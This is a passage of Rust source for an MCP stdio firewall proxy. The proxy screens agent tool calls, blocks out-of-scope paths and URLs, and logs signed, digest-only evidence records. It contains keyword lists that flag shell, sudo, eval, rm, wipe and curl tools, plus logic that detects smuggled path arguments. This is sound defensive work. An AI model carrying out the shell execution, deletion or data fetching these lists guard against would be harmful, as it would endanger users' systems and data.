    // Never persist raw tool arguments: they often carry secrets or payloads.
    // Commit to the canonical JSON with BLAKE3 + SHA-256 instead.
    attributes.insert(
        "arguments_digest".to_string(),
        json!(digest_value(&outcome.arguments)),
    );
    attributes.insert("action".to_string(), json!(outcome.action));
    attributes.insert("target".to_string(), json!(outcome.target));
    attributes.insert("policy".to_string(), json!(outcome.policy));
    attributes.insert("verdict".to_string(), json!(outcome.effective_verdict()));
    attributes.insert("blocked".to_string(), json!(outcome.blocked));
    attributes.insert(
        "decision_hash".to_string(),
        json!(outcome.decision.decision_hash),
    );
    attributes.insert(
        "policy_version".to_string(),
        json!(outcome.decision.policy_version),
    );
    attributes.insert("reasons".to_string(), json!(outcome.effective_reasons()));
    attributes.insert("evidence_refs".to_string(), json!(outcome.evidence_refs));
    attributes.insert("latency_us".to_string(), json!(outcome.latency_us));
    // Record whether the Ed25519-signed qat-scope layer actually ran, and
    // which token authorized the call (also committed via evidence_refs).
    attributes.insert(
        "signed_scope_layer".to_string(),
        json!(if outcome.signed_scope_ran {
            "qat-scope-ed25519"
        } else {
            "not-configured"
        }),
    );
    if let Some(token_id) = &outcome.scope_token_id {
        attributes.insert("scope_token_id".to_string(), json!(token_id));
    }
    if let Some(rule) = &outcome.capsule_rule {
        attributes.insert("capsule_blocked".to_string(), json!(true));
        attributes.insert("capsule_rule".to_string(), json!(rule));
        attributes.insert(
            "t0_verdict".to_string(),
            json!(outcome.decision.verdict.as_str()),
        );
    }

    let tool_label = if outcome.tool.is_empty() {
        "(unnamed tool)".to_string()
    } else {
        truncate_chars(&outcome.tool, 64)
    };
    let label = format!("proxy {} {}", outcome.effective_verdict(), tool_label);

    let draft = NodeDraft {
        kind: NodeKind::OperatorDecision,
        label,
        attributes,
        evidence: EvidenceClass::Observed,
        parents: parent.map(ToOwned::to_owned).into_iter().collect(),
        created_at_us,
    };
    runtime
        .ledger
        .append_node(draft)
        .map_err(|error| anyhow!("appending proxy decision to the signed ledger: {error}"))
}

/// Append one signed `operator_decision` node with `record_type=tool_result`
/// for a child JSON-RPC response that answers a forwarded `tools/call`.
///
/// The raw response is never stored: only its BLAKE3 + SHA-256 digest, byte
/// length, JSON-RPC id and ok/error status are committed. This is the
/// `decide -> act -> result` half of the proxy evidence trail. It is a
/// best-effort correlation by JSON-RPC `id` over the relayed stdout stream: a
/// server that answers with a different id, or not at all, yields no result
/// record (the absence of a result node is not proof the tool did not run).
#[allow(clippy::too_many_arguments)]
pub fn append_tool_result_record(
    runtime: &QatRuntime,
    session_id: &str,
    call_index: usize,
    tool: &str,
    request_id: &Value,
    response_line: &[u8],
    decision_hash: &str,
    decision_node: Option<&str>,
) -> Result<LedgerNode> {
    let response: Value =
        serde_json::from_slice(trim_end_ascii(response_line)).unwrap_or(Value::Null);
    let is_error = response.get("error").is_some();
    let digest = digest_bytes(response_line);
    let mut attributes = BTreeMap::new();
    attributes.insert("component".to_string(), json!("qat-proxy"));
    attributes.insert("record_type".to_string(), json!("tool_result"));
    attributes.insert("session_id".to_string(), json!(session_id));
    attributes.insert("call_index".to_string(), json!(call_index));
    attributes.insert("tool".to_string(), json!(tool));
    attributes.insert("request_id".to_string(), json!(request_id));
    attributes.insert("decision_hash".to_string(), json!(decision_hash));
    attributes.insert("response_digest".to_string(), json!(digest));
    attributes.insert("response_bytes".to_string(), json!(response_line.len()));
    attributes.insert(
        "status".to_string(),
        json!(if is_error { "error" } else { "ok" }),
    );
    attributes.insert("is_error".to_string(), json!(is_error));
    attributes.insert(
        "correlation".to_string(),
        json!("json-rpc-id matched relayed child stdout"),
    );
    let label = format!("proxy tool_result {}", truncate_chars(tool, 64));
    let draft = NodeDraft {
        kind: NodeKind::OperatorDecision,
        label,
        attributes,
        evidence: EvidenceClass::Observed,
        parents: decision_node.map(ToOwned::to_owned).into_iter().collect(),
        created_at_us: None,
    };
    runtime
        .ledger
        .append_node(draft)
        .map_err(|error| anyhow!("appending proxy tool_result to the signed ledger: {error}"))
}

/// Export a signed `.qat-proof` to `path`, re-read it and verify it offline.
pub fn write_and_verify_proof(runtime: &QatRuntime, path: &Path) -> Result<ProxyProof> {
    let bundle = runtime
        .ledger
        .write_sijill("", path)
        .map_err(|error| anyhow!("writing signed proof {}: {error}", path.display()))?;
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("re-reading proof {}", path.display()))?;
    let verified = match SijillBundle::verify_json(&raw) {
        Ok(verified) => verified.verify().is_ok(),
        Err(error) => {
            return Err(anyhow!(
                "offline verification of proof {} failed: {error}",
                path.display()
            ))
        }
    };
    if !verified {
        bail!("offline verification of proof {} failed", path.display());
    }
    Ok(ProxyProof {
        path: path.to_path_buf(),
        head: bundle.head().to_string(),
        records: bundle.record_count(),
        verified: true,
    })
}

/// Load an explicit qat-brain `ScopeRequest` JSON grant file.
pub fn load_scope_grant(path: &Path) -> Result<ScopeRequest> {
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("reading scope grant {}", path.display()))?;
    serde_json::from_str::<ScopeRequest>(&raw).with_context(|| {
        format!(
            "parsing scope grant {} (expected {{\"allowed_operations\": [...], \"allowed_domains\": [...], \"allowed_cidrs\": [...]}})",
            path.display()
        )
    })
}

fn build_gate(
    workspace: &Path,
    auto_scope: bool,
    grant: Option<&Path>,
    token: Option<&Path>,
    home: &Path,
) -> Result<Gate> {
    // `--scope-grant FILE` accepts either an inline qat-brain ScopeRequest JSON
    // (unsigned) or a real Ed25519-signed qat-scope token file. A signed token
    // is never treated as an inline grant: it is verified (signature, issuer,
    // TTL, revocation) and applied as the additional signed layer.
    if let Some(path) = grant.filter(|path| looks_like_signed_scope_token(path)) {
        if token.is_some() {
            bail!(
                "pass the signed qat-scope token either as --scope-grant or --scope-token, not both"
            );
        }
        return Ok(Gate::auto(workspace)?.with_signed_scope(load_signed_scope(home, path)?));
    }
    let gate = if let Some(path) = grant {
        Gate::with_scope(workspace, load_scope_grant(path)?)?
    } else if auto_scope || token.is_some() {
        Gate::auto(workspace)?
    } else {
        Gate::deny_all(workspace)?
    };
    match token {
        Some(path) => Ok(gate.with_signed_scope(load_signed_scope(home, path)?)),
        None => Ok(gate),
    }
}

/// True when `path` parses as JSON carrying the signed-token shape
/// (`grants` + `issuer_public_key` + `signature`). Inline ScopeRequest grants
/// never have those fields.
fn looks_like_signed_scope_token(path: &Path) -> bool {
    let Ok(raw) = std::fs::read_to_string(path) else {
        return false;
    };
    let Ok(value) = serde_json::from_str::<Value>(&raw) else {
        return false;
    };
    value.get("grants").is_some()
        && value.get("issuer_public_key").is_some()
        && value.get("signature").is_some()
}

/// Run the stdio MCP firewall until the agent closes stdin (or the child dies).
///
/// Human-readable diagnostics go to stderr only; stdout carries nothing but
/// JSON-RPC lines (relayed child stdout + QAT block errors).
pub fn run_proxy(args: &ProxyArgs) -> Result<ProxyReport> {
    if args.command.is_empty() {
        bail!("qat proxy needs an MCP server command after `--`");
    }
    let workspace = match &args.workspace {
        Some(path) => path.clone(),
        None => std::env::current_dir().context("resolving the current directory as workspace")?,
    };
    let home = args.home.clone().unwrap_or_else(qat_core_lib::data_dir);
    let gate = build_gate(
        &workspace,
        args.auto_scope,
        args.scope_grant.as_deref(),
        args.scope_token.as_deref(),
        &home,
    )?;
    // Layered immunity: verified capsules applied to this QAT home deny matching
    // calls even when the T0 gate would allow them.
    let gate = gate.with_capsule_rules(crate::capsule::load_deny_rules(&home));
    if let Some(signed) = &gate.signed_scope {
        eprintln!(
            "qat proxy: signed qat-scope layer ACTIVE — Ed25519 token {} (expires_at_us {}); every allowed tools/call must also pass it",
            signed.token_id(),
            signed.expires_at_us()
        );
    }
    let runtime = QatRuntime::open(&home)
        .map_err(|error| anyhow!("opening QAT home {}: {error}", home.display()))?;
    let session_id = Uuid::new_v4().to_string();

    let mut child = Command::new(&args.command[0])
        .args(&args.command[1..])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .with_context(|| format!("spawning MCP server `{}`", args.command.join(" ")))?;

    let mut child_stdin = child
        .stdin
        .take()
        .ok_or_else(|| anyhow!("MCP server stdin pipe was not created"))?;
    let child_stdout = child
        .stdout
        .take()
        .ok_or_else(|| anyhow!("MCP server stdout pipe was not created"))?;
    let child_stderr = child
        .stderr
        .take()
        .ok_or_else(|| anyhow!("MCP server stderr pipe was not created"))?;

    // Relay child stdout byte-for-byte, preserving line boundaries, and keep a
    // bounded copy so forwarded tools/call responses can be committed as
    // `tool_result` records at session end.
    let captured_stdout: Arc<Mutex<Vec<Vec<u8>>>> = Arc::new(Mutex::new(Vec::new()));
    let stdout_for_capture = Arc::clone(&captured_stdout);
    let stdout_handle = thread::spawn(move || {
        let mut reader = BufReader::new(child_stdout);
        let mut buffer = Vec::new();
        loop {
            buffer.clear();
            match reader.read_until(b'\n', &mut buffer) {
                Ok(0) => break,
                Ok(_) => {
                    if let Ok(mut store) = stdout_for_capture.lock() {
                        let stored: usize = store.iter().map(Vec::len).sum();
                        if stored + buffer.len() <= 4 * 1024 * 1024 {
                            store.push(buffer.clone());
                        }
                    }
                    let stdout = std::io::stdout();
                    let mut lock = stdout.lock();
                    if lock.write_all(&buffer).is_err() {
                        let _ = lock.flush();
                        break;
                    }
                    let _ = lock.flush();
                }
                Err(error) if error.kind() == ErrorKind::Interrupted => continue,
                Err(_) => break,
            }
        }
    });

    // Capture child stderr (bounded) and relay it to our stderr as well.
    let captured_stderr: Arc<Mutex<Vec<u8>>> = Arc::new(Mutex::new(Vec::new()));
    let stderr_handle = {
        let captured = Arc::clone(&captured_stderr);
        thread::spawn(move || {
            let mut reader = BufReader::new(child_stderr);
            let mut buffer = [0u8; 4096];
            loop {
                match reader.read(&mut buffer) {
                    Ok(0) => break,
                    Ok(count) => {
                        if let Ok(mut store) = captured.lock() {
                            store.extend_from_slice(&buffer[..count]);
                            if store.len() > 1_048_576 {
                                let excess = store.len() - 1_048_576;
                                store.drain(..excess);
                            }
                        }
                        let stderr = std::io::stderr();
                        let mut lock = stderr.lock();
                        let _ = lock.write_all(&buffer[..count]);
                        let _ = lock.flush();
                    }
                    Err(error) if error.kind() == ErrorKind::Interrupted => continue,
                    Err(_) => break,
                }
            }
        })
    };

    let mut decisions = 0usize;
    let mut allowed = 0usize;
    let mut blocked = 0usize;
    let mut other_blocked = 0usize;
    let mut ledger_index = 0usize;
    let mut rejected_lines = 0usize;
    let mut last_node: Option<String> = None;
    let mut fatal: Option<anyhow::Error> = None;
    // Forwarded tools/call requests awaiting a child response, keyed by the
    // canonical JSON encoding of the JSON-RPC id.
    let mut pending_calls: BTreeMap<String, ForwardedCall> = BTreeMap::new();

    let stdin = std::io::stdin();
    let mut reader = BufReader::new(stdin.lock());
    let mut line: Vec<u8> = Vec::new();

    'read: loop {
        line.clear();
        match reader.read_until(b'\n', &mut line) {
            Ok(0) => break,
            Ok(_) => {}
            Err(error) if error.kind() == ErrorKind::Interrupted => continue,
            Err(error) => {
                fatal = Some(anyhow!("reading agent stdin: {error}"));
                break;
            }
        }
        if line.iter().all(u8::is_ascii_whitespace) {
            continue;
        }
        let parsed: Value = match serde_json::from_slice(trim_end_ascii(&line)) {
            Ok(value) => value,
            Err(error) => {
                // Fail closed: a line the proxy cannot parse is never forwarded
                // verbatim (a wrapped server might use a more lenient parser).
                let response = json!({
                    "jsonrpc": "2.0",
                    "id": Value::Null,
                    "error": {
                        "code": -32700,
                        "message": format!(
                            "QAT blocked: malformed JSON-RPC line — {}; the line was not forwarded to the MCP server",
                            truncate_chars(&error.to_string(), 200)
                        )
                    }
                });
                write_json_line(&response);
                rejected_lines += 1;
                eprintln!(
                    "qat proxy: rejected malformed JSON-RPC line (parse error) — not forwarded: {}",
                    truncate_chars(&error.to_string(), 160)
                );
                continue;
            }
        };
        let value = &parsed;
        let mut forward = true;

        {
            match screen_message(&gate, value) {
                Screen::Blocked {
                    outcome,
                    response,
                    note,
                } => {
                    ledger_index += 1;
                    let is_tool_call = value
                        .get("method")
                        .and_then(Value::as_str)
                        .is_some_and(|method| normalized_method(method) == "tools/call");
                    forward = false;
                    match append_decision_record(
                        &runtime,
                        &session_id,
                        ledger_index,
                        &outcome,
                        last_node.as_deref(),
                        None,
                    ) {
                        Ok(node) => last_node = Some(node.id),
                        Err(error) => {
                            // Fail closed: no evidence, no forwarded action.
                            let id = value.get("id").cloned().unwrap_or(Value::Null);
                            let response = ledger_failure_response(&id, &outcome, &error);
                            write_json_line(&response);
                            if is_tool_call {
                                decisions += 1;
                                blocked += 1;
                            } else {
                                other_blocked += 1;
                            }
                            eprintln!(
                                "qat proxy: blocked tools/call `{}` — evidence ledger failure",
                                tool_label(&outcome.tool)
                            );
                            fatal = Some(error);
                            break 'read;
                        }
                    }
                    if is_tool_call {
                        decisions += 1;
                        blocked += 1;
                    } else {
                        other_blocked += 1;
                    }
                    write_json_line(&response);
                    eprintln!("qat proxy: {note}");
                }
                Screen::Forward(Some(outcome)) => {
                    ledger_index += 1;
                    decisions += 1;
                    let request_id = value.get("id").cloned().unwrap_or(Value::Null);
                    let request_key = serde_json::to_string(&request_id).unwrap_or_default();
                    match append_decision_record(
                        &runtime,
                        &session_id,
                        ledger_index,
                        &outcome,
                        last_node.as_deref(),
                        None,
                    ) {
                        Ok(node) => {
                            pending_calls.insert(
                                request_key,
                                ForwardedCall {
                                    call_index: ledger_index,
                                    tool: outcome.tool.clone(),
                                    decision_hash: outcome.decision.decision_hash.clone(),
                                    decision_node: Some(node.id.clone()),
                                },
                            );
                            last_node = Some(node.id);
                        }
                        Err(error) => {
                            let id = request_id;
                            let response = ledger_failure_response(&id, &outcome, &error);
                            write_json_line(&response);
                            blocked += 1;
                            eprintln!(
                                "qat proxy: blocked tools/call `{}` — evidence ledger failure",
                                tool_label(&outcome.tool)
                            );
                            fatal = Some(error);
                            break 'read;
                        }
                    }
                    allowed += 1;
                }
                Screen::Forward(None) => {}
            }
        }

        if forward {
            if let Err(error) = write_forwarded(&mut child_stdin, &line) {
                fatal = Some(anyhow!(
                    "forwarding a message to the MCP server failed: {error}"
                ));
                break;
            }
        }
    }

    // Close the child's stdin and let it finish; its stdout/stderr threads drain
    // the pipes so this cannot deadlock on a full pipe.
    let _ = child_stdin.flush();
    drop(child_stdin);

    let status = match child.wait() {
        Ok(status) => Some(status),
        Err(error) => {
            if fatal.is_none() {
                fatal = Some(anyhow!("waiting for the MCP server to exit: {error}"));
            }
            None
        }
    };
    let _ = stdout_handle.join();
    let _ = stderr_handle.join();

    // Commit a signed `tool_result` for every relayed child response that
    // answers a forwarded tools/call (best-effort correlation by JSON-RPC id).
    let mut result_records = 0usize;
    {
        let captured = captured_stdout
            .lock()
            .map(|store| store.clone())
            .unwrap_or_default();
        for raw in &captured {
            let Ok(response) = serde_json::from_slice::<Value>(trim_end_ascii(raw)) else {
                continue;
            };
            let Some(object) = response.as_object() else {
                continue;
            };
            if object.contains_key("method") {
                continue;
            }
            let Some(request_id) = object.get("id") else {
                continue;
            };
            let key = serde_json::to_string(request_id).unwrap_or_default();
            let Some(call) = pending_calls.remove(&key) else {
                continue;
            };
            match append_tool_result_record(
                &runtime,
                &session_id,
                call.call_index,
                &call.tool,
                request_id,
                raw,
                &call.decision_hash,
                call.decision_node.as_deref(),
            ) {
                Ok(node) => {
                    result_records += 1;
                    let _ = node;
                }
                Err(error) => {
                    eprintln!("qat proxy: recording tool_result failed — {error:#}");
                    if fatal.is_none() {
                        fatal = Some(error);
                    }
                }
            }
        }
        if !pending_calls.is_empty() {
            eprintln!(
                "qat proxy: {} forwarded tools/call request(s) had no correlatable child response; no tool_result record was written for them",
                pending_calls.len()
            );
        }
    }

    let child_stderr_bytes = captured_stderr.lock().map(|store| store.len()).unwrap_or(0);
    if child_stderr_bytes > 0 {
        let needs_newline = captured_stderr
            .lock()
            .map(|store| !store.is_empty() && !store.ends_with(b"\n"))
            .unwrap_or(false);
        if needs_newline {
            eprintln!();
        }
    }

    let mut proof = None;
    if let Some(path) = &args.proof_out {
        match write_and_verify_proof(&runtime, path) {
            Ok(written) => {
                eprintln!(
                    "qat proxy: signed proof {} — head {}, records {}, verified=true",
                    written.path.display(),
                    written.head,
                    written.records
                );
                proof = Some(written);
            }
            Err(error) => {
                eprintln!("qat proxy: proof export FAILED — {error:#}");
                if fatal.is_none() {
                    fatal = Some(error);
                }
            }
        }
    }

    let mut ledger_records = runtime.ledger.len().unwrap_or(0);
    let mut ledger_head = runtime.ledger.head().ok().flatten();
    match runtime.ledger.verify() {
        Ok(report) => {
            let ledger_valid = report.valid;
            ledger_records = report.records;
            ledger_head = if report.head.is_empty() {
                None
            } else {
                Some(report.head)
            };
            eprintln!(
                "qat proxy: session {session_id} — {decisions} tools/call decision(s): {allowed} allowed, {blocked} blocked"
            );
            eprintln!(
                "qat proxy: {result_records} signed tool_result record(s) appended for relayed child responses"
            );
            if other_blocked > 0 {
                eprintln!(
                    "qat proxy: {other_blocked} non-tools/call MCP method or malformed frame(s) denied (not counted as tools/call decisions)"
                );
            }
            if rejected_lines > 0 {
                eprintln!(
                    "qat proxy: {rejected_lines} malformed JSON-RPC line(s) rejected and not forwarded"
                );
            }
            eprintln!(
                "qat proxy: ledger {} — {ledger_records} record(s), head {}, integrity {}",
                home.join("ledger.db").display(),
                ledger_head.as_deref().unwrap_or("(empty)"),
                if ledger_valid { "VALID" } else { "INVALID" }
            );
            if !ledger_valid {
                let message = format!(
                    "ledger integrity verification failed: {}",
                    report.issues.join("; ")
                );
                eprintln!("qat proxy: {message}");
                if fatal.is_none() {
                    fatal = Some(anyhow!(message));
                }
            }
        }
        Err(error) => {
            let message = format!("ledger integrity verification failed: {error}");
            eprintln!("qat proxy: {message}");
            if fatal.is_none() {
                fatal = Some(anyhow!(message));
            }
        }
    }
    eprintln!("qat proxy: child stderr captured ({child_stderr_bytes} byte(s))");

    if let Some(error) = fatal {
        return Err(error);
    }

    Ok(ProxyReport {
        session_id,
        exit_code: status.and_then(|status| status.code()).unwrap_or(1),
        decisions,
        allowed,
        blocked,
        proof,
        ledger_records,
        ledger_head,
        child_stderr_bytes,
        result_records,
        other_blocked,
    })
}

fn ledger_failure_response(id: &Value, outcome: &GateOutcome, error: &anyhow::Error) -> Value {
    let mut response = outcome.rpc_error(id);
    if let Some(object) = response.get_mut("error").and_then(Value::as_object_mut) {
        object.insert(
            "message".to_string(),
            json!(format!(
                "QAT blocked: evidence ledger append failed — {}",
                truncate_chars(&error.to_string(), 240)
            )),
        );
    }
    response
}

fn batch_error_response(outcome: &GateOutcome) -> Value {
    let mut response = outcome.rpc_error(&Value::Null);
    if let Some(object) = response.get_mut("error").and_then(Value::as_object_mut) {
        object.insert(
            "message".to_string(),
            json!("QAT blocked: JSON-RPC batches are not supported by qat proxy; send one request per line"),
        );
    }
    response
}

fn tool_label(tool: &str) -> &str {
    if tool.is_empty() {
        "(unnamed tool)"
    } else {
        tool
    }
}

fn trim_end_ascii(bytes: &[u8]) -> &[u8] {
    let mut end = bytes.len();
    while end > 0 && bytes[end - 1].is_ascii_whitespace() {
        end -= 1;
    }
    &bytes[..end]
}

fn write_json_line(value: &Value) {
    let Ok(mut text) = serde_json::to_string(value) else {
        return;
    };
    text.push('\n');
    let stdout = std::io::stdout();
    let mut lock = stdout.lock();
    let _ = lock.write_all(text.as_bytes());
    let _ = lock.flush();
}

fn write_forwarded(stdin: &mut impl Write, bytes: &[u8]) -> std::io::Result<()> {
    stdin.write_all(bytes)?;
    if !bytes.ends_with(b"\n") {
        stdin.write_all(b"\n")?;
    }
    stdin.flush()
}

// ---------------------------------------------------------------------------
// Tool -> (action, target) mapping
// ---------------------------------------------------------------------------

const EXEC_KEYWORDS: &[&str] = &[
    "exec",
    "execute",
    "run",
    "shell",
    "bash",
    "sh",
    "cmd",
    "command",
    "powershell",
    "terminal",
    "spawn",
    "subprocess",
    "eval",
    "sudo",
    "kill",
];
const DELETE_KEYWORDS: &[&str] = &[
    "delete", "remove", "unlink", "rmdir", "rm", "destroy", "wipe", "purge", "drop", "erase",
    "truncate",
];
const WRITE_KEYWORDS: &[&str] = &[
    "write", "create", "edit", "patch", "append", "upload", "put", "rename", "move", "mkdir",
    "touch", "save", "chmod", "modify", "update", "insert", "replace", "copy", "extract",
];
const WEB_KEYWORDS: &[&str] = &[
    "fetch", "http", "https", "web", "browse", "url", "curl", "download", "request", "browser",
];
const LIST_KEYWORDS: &[&str] = &[
    "list",
    "ls",
    "dir",
    "glob",
    "find",
    "search",
    "grep",
    "walk",
    "tree",
    "enumerate",
    "scan",
];
const READ_KEYWORDS: &[&str] = &[
    "read", "get", "cat", "view", "open", "load", "inspect", "stat", "head", "tail", "show",
    "describe", "lookup", "query", "status", "info",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ToolClass {
    Execute,
    Delete,
    Write,
    Web,
    List,
    Read,
    Unknown,
}

struct MappedCall {
    action: Option<String>,
    target: Option<String>,
    risk: &'static str,
    evidence_refs: Vec<String>,
}

struct ResolvedTarget {
    target: String,
    evidence_ref: Option<String>,
}

/// Split a tool name into lowercase words at separators and camelCase boundaries.
pub(crate) fn tokenize_tool(name: &str) -> Vec<String> {
    let chars: Vec<char> = name.chars().collect();
    let mut tokens: Vec<String> = Vec::new();
    let mut current = String::new();
    for (index, ch) in chars.iter().copied().enumerate() {
        if !ch.is_ascii_alphanumeric() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
            continue;
        }
        if ch.is_ascii_uppercase() && !current.is_empty() {
            let previous_lower = index > 0 && chars[index - 1].is_ascii_lowercase();
            let next_lower = chars
                .get(index + 1)
                .map(|next| next.is_ascii_lowercase())
                .unwrap_or(false);
            if previous_lower || next_lower {
                tokens.push(std::mem::take(&mut current));
            }
        }
        current.push(ch.to_ascii_lowercase());
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn classify_tool(tool: &str) -> (ToolClass, String) {
    let tokens = tokenize_tool(tool);
    let joined = tokens.concat();
    let has = |keywords: &[&str]| {
        keywords.iter().any(|keyword| {
            tokens.iter().any(|token| token == keyword)
                || (keyword.len() >= 4 && joined.contains(keyword))
        })
    };
    if has(EXEC_KEYWORDS) {
        return (ToolClass::Execute, "execute".to_string());
    }
    if has(DELETE_KEYWORDS) {
        return (ToolClass::Delete, "delete".to_string());
    }
    if has(WRITE_KEYWORDS) {
        return (ToolClass::Write, "write".to_string());
    }
    if has(WEB_KEYWORDS) {
        return (ToolClass::Web, "recon".to_string());
    }
    if has(LIST_KEYWORDS) {
        return (ToolClass::List, "list".to_string());
    }
    if has(READ_KEYWORDS) {
        return (ToolClass::Read, "read".to_string());
    }
    let sanitized = tool
        .chars()
        .map(|ch| {
            let lower = ch.to_ascii_lowercase();
            if lower.is_ascii_lowercase()
                || lower.is_ascii_digit()
                || matches!(lower, '_' | '-' | '.' | ':' | '/')
            {
                lower
            } else {
                '_'
            }
        })
        .collect::<String>();
    let sanitized = sanitized.trim_matches('_').to_string();
    let sanitized = if sanitized.is_empty() {
        "unnamed".to_string()
    } else {
        truncate_chars(&sanitized, 120)
    };
    (ToolClass::Unknown, format!("mcp.{sanitized}"))
}

fn map_tool_call(workspace: &Path, tool: &str, arguments: &Value, auto_policy: bool) -> MappedCall {
    let tool = tool.trim();
    let mut evidence_refs = vec!["mcp:tools/call".to_string()];
    let invalid_name =
        tool.is_empty() || tool.chars().any(char::is_control) || tool.chars().count() > 256;

    if invalid_name {
        let resolved = resolve_target(workspace, false, arguments, auto_policy);
        if let Some(resolved) = &resolved {
            if let Some(reference) = &resolved.evidence_ref {
                evidence_refs.push(reference.clone());
            }
        }
        if !tool.is_empty() {
            evidence_refs.push(format!("tool:{}", sanitize_ref(&truncate_chars(tool, 128))));
        }
        return MappedCall {
            action: if tool.is_empty() {
                None
            } else {
                Some("mcp.invalid_tool_name".to_string())
            },
            target: resolved.map(|resolved| resolved.target),
            risk: "low",
            evidence_refs,
        };
    }

    let (class, action) = classify_tool(tool);
    evidence_refs.push(format!("tool:{}", sanitize_ref(tool)));
    let risk = match class {
        ToolClass::Execute => "high",
        ToolClass::Delete | ToolClass::Write => "medium",
        ToolClass::Web | ToolClass::List | ToolClass::Read | ToolClass::Unknown => "low",
    };
    let resolved = resolve_target(workspace, class == ToolClass::Web, arguments, auto_policy);
    if let Some(resolved) = &resolved {
        if let Some(reference) = &resolved.evidence_ref {
            evidence_refs.push(reference.clone());
        }
    }
    MappedCall {
        action: Some(action),
        target: resolved.map(|resolved| resolved.target),
        risk,
        evidence_refs,
    }
}

/// Lowercase alphanumeric form of an argument key, used to recognise aliases
/// such as `filePath`, `file_path`, `FILE-PATH` and `filepath`.
fn normalized_key(key: &str) -> String {
    key.chars()
        .filter(|ch| ch.is_ascii_alphanumeric())
        .map(|ch| ch.to_ascii_lowercase())
        .collect()
}

fn is_path_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "path"
            | "file"
            | "filename"
            | "filepath"
            | "filedir"
            | "filelocation"
            | "dir"
            | "directory"
            | "folder"
            | "cwd"
            | "workdir"
            | "workingdir"
            | "targetpath"
            | "sourcepath"
            | "destinationpath"
            | "inputpath"
            | "outputpath"
            | "readpath"
            | "writepath"
            | "root"
            | "rootdir"
            | "relativepath"
            | "abspath"
            | "location"
            | "localpath"
            | "basedir"
            | "basepath"
            | "target"
            | "source"
            | "destination"
    )
}

fn is_url_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "url"
            | "uri"
            | "endpoint"
            | "href"
            | "link"
            | "targeturl"
            | "weburl"
            | "requesturl"
            | "callback"
            | "callbackurl"
            | "webhook"
            | "webhookurl"
            | "baseurl"
            | "apiurl"
            | "downloadurl"
            | "fetchurl"
            | "redirecturl"
    )
}

fn is_host_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "host" | "hostname" | "domain" | "server" | "site" | "authority"
    )
}

/// Recursively collect every string stored under an argument key matching
/// `matcher` (including nested objects and arrays of strings). Considering all
/// aliases, not just the first one, is what closes the "safe `path` plus
/// hostile `filePath`" smuggling trick.
fn collect_matching_strings(
    value: &Value,
    matcher: fn(&str) -> bool,
    out: &mut Vec<String>,
    depth: usize,
) {
    if depth > 10 {
        return;
    }
    match value {
        Value::Object(map) => {
            for (key, child) in map {
                if matcher(key) {
                    // A target-like key must hold a string (or an array of
                    // strings). An object such as `{"path": {"$ne": "..."}}` is
                    // never a legitimate path/URL; fail closed with a control
                    // sentinel that the target validators reject.
                    if collect_leaf_strings(child, out, depth + 1) {
                        out.push("\u{0}".to_string());
                    }
                } else {
                    collect_matching_strings(child, matcher, out, depth + 1);
                }
            }
        }
        Value::Array(items) => {
            for item in items {
                collect_matching_strings(item, matcher, out, depth + 1);
            }
        }
        _ => {}
    }
}

/// Returns `true` when a non-string container (object / deeply nested value) is
/// found under a target-like key, which the caller turns into a fail-closed
/// sentinel.
fn collect_leaf_strings(value: &Value, out: &mut Vec<String>, depth: usize) -> bool {
    if depth > 10 {
        return true;
    }
    match value {
        Value::String(text) => {
            if !text.trim().is_empty() {
                out.push(text.clone());
            }
            false
        }
        Value::Array(items) => {
            let mut suspicious = false;
            for item in items {
                suspicious |= collect_leaf_strings(item, out, depth + 1);
            }
            suspicious
        }
        Value::Object(_) => true,
        _ => false,
    }
}

/// Resolve every path/URL/host-like argument value and fail closed on
/// disagreement:
///
/// * if any candidate escapes the workspace (or cannot be parsed), that
///   escaping target is returned so the brain denies the call;
/// * if two candidates disagree about the target (`path` says inside,
///   `filePath` says outside; `url` says localhost, `callback` says an external
///   host), a synthetic `conflict-….outside.qat` target is returned so the
///   brain denies the call;
/// * only when every candidate agrees on one in-scope target is that target
///   returned.
fn resolve_target(
    workspace: &Path,
    _wants_web: bool,
    arguments: &Value,
    auto_policy: bool,
) -> Option<ResolvedTarget> {
    if arguments.as_object().is_none() {
        return None;
    }
    let mut path_values = Vec::new();
    let mut url_values = Vec::new();
    let mut host_values = Vec::new();
    collect_matching_strings(arguments, is_path_argument_key, &mut path_values, 0);
    collect_matching_strings(arguments, is_url_argument_key, &mut url_values, 0);
    collect_matching_strings(arguments, is_host_argument_key, &mut host_values, 0);

    let mut candidates: Vec<ResolvedTarget> = Vec::new();
    let mut escaped: Option<ResolvedTarget> = None;

    for raw in &path_values {
        let trimmed = raw.trim();
        let candidate = if trimmed.contains("://") || trimmed.starts_with("//") {
            match web_target(trimmed, "url", auto_policy) {
                Some(candidate) => candidate,
                None => return None,
            }
        } else {
            path_target(workspace, raw)
        };
        if candidate.target.ends_with(".outside.qat") {
            escaped = Some(candidate);
            break;
        }
        candidates.push(candidate);
    }
    if escaped.is_none() {
        for raw in &url_values {
            match web_target(raw, "url", auto_policy) {
                Some(candidate) => {
                    if candidate.target.ends_with(".outside.qat") {
                        escaped = Some(candidate);
                        break;
                    }
                    candidates.push(candidate);
                }
                None => return None,
            }
        }
    }
    if escaped.is_none() {
        for raw in &host_values {
            match web_target(raw, "host", auto_policy) {
                Some(candidate) => {
                    if candidate.target.ends_with(".outside.qat") {
                        escaped = Some(candidate);
                        break;
                    }
                    candidates.push(candidate);
                }
                None => return None,
            }
        }
    }
    if let Some(escaped) = escaped {
        return Some(escaped);
    }

    let mut unique: Vec<ResolvedTarget> = Vec::new();
    for candidate in candidates {
        if !unique
            .iter()
            .any(|existing| existing.target == candidate.target)
        {
            unique.push(candidate);
        }
    }
    match unique.len() {
        0 => None,
        1 => unique.into_iter().next(),
        _ => {
            let mut hasher = blake3::Hasher::new();
            hasher.update(b"qat.proxy.conflicting-arguments\0");
            for candidate in &unique {
                hasher.update(candidate.target.as_bytes());
                hasher.update(b"\n");
            }
            let digest = hasher.finalize().to_hex().to_string();
            let mut labels: Vec<&str> = unique
